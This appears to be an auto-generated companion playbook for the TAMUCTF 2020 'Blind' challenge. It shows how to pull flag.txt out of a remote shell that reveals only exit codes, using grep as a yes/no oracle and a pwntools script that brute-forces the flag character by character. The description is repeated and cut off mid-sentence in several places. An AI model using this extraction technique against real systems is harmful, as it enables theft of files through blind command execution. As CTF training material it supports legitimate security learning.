# Blind

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-065D6A007C9079E9`
> Repository: apoirrier/CTFs-writeups
> Original path: TAMUCTF2020/Misc/Blind.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TAMUCTF2020/Misc/Blind.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TAMUCTF 2020
**Difficulty:** 

## Description

By connecting to the resource, the program prints "Execute: " and we can enter text. Then depending on what text is entered, a number is given back. Some examples: Best guess is that the output is the error code sent by the command. This page gives some examples of error codes: 0: success 1: general errors 127: command not found Therefore as the challenge name suggests, we need to find the flag but without seeing the output of commands given, only their error codes. We have seen that flag.txt exists, so we now need to fetch its content. First I have tried to send the flag via mail or on a TCP server, but without success (seems like all ports are closed except port 22). Plus we cannot install

## Concept

Reproduce the documented solution for Blind and recover the flag.

## Objective

Reproduce the documented solution for Blind and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 3/3 snippets parsed; none executed.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

netcat, python, pwntools

## Phases

### exploitation: Solution

By connecting to the resource, the program prints "Execute: " and we can enter text. Then depending on what text is entered, a number is given back. Some examples: Best guess is that the output is the error code sent by the command. This page gives some examples of error codes: 0: success 1: general errors 127: command not found Therefore as the challenge name suggests, we need to find the flag but without seeing the output of commands given, only their error codes. We have seen that flag.txt ex

```bash
cat flag.txt | grep 'input'
```

**Expected:** output is the error code sent by the command.

### exploitation: Solution (command 2)

By connecting to the resource, the program prints "Execute: " and we can enter text. Then depending on what text is entered, a number is given back. Some examples: Best guess is that the output is the error code sent by the command. This page gives some examples of error codes: 0: success 1: general errors 127: command not found Therefore as the challenge name suggests, we need to find the flag but without seeing the output of commands given, only their error codes. We have seen that flag.txt ex

```bash
cat flag.txt | grep 'input'
=> 1
cat flag.txt | grep 'gigem{'
=> 0
```

**Expected:** output is the error code sent by the command.

### exploitation: Solution (command 3)

By connecting to the resource, the program prints "Execute: " and we can enter text. Then depending on what text is entered, a number is given back. Some examples: Best guess is that the output is the error code sent by the command. This page gives some examples of error codes: 0: success 1: general errors 127: command not found Therefore as the challenge name suggests, we need to find the flag but without seeing the output of commands given, only their error codes. We have seen that flag.txt ex

```python
from pwn import *

sh = remote('challenges.tamuctf.com', 3424)

print(sh.recvuntil("Execute: "))

found = "gigem{"
while '}' not in found:
    for c in '.abcdefghijklmnopqrstuvwxyz0123456789_ABCDEFGHIJKLMNOPQRSTUVWXYZ}':
        sh.sendline("cat flag.txt | grep '" + found + c + "'")
        rcv = sh.recv()
        if rcv[0] == ord('0'):
            found = found + c
            print()
            print(found)
            break
        elif rcv[0] != ord('1'):
            print("Try again: {}".format(rcv))
            break
```

**Expected:** output is the error code sent by the command.

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `TAMUCTF2020/Misc/Blind.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TAMUCTF2020/Misc/Blind.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
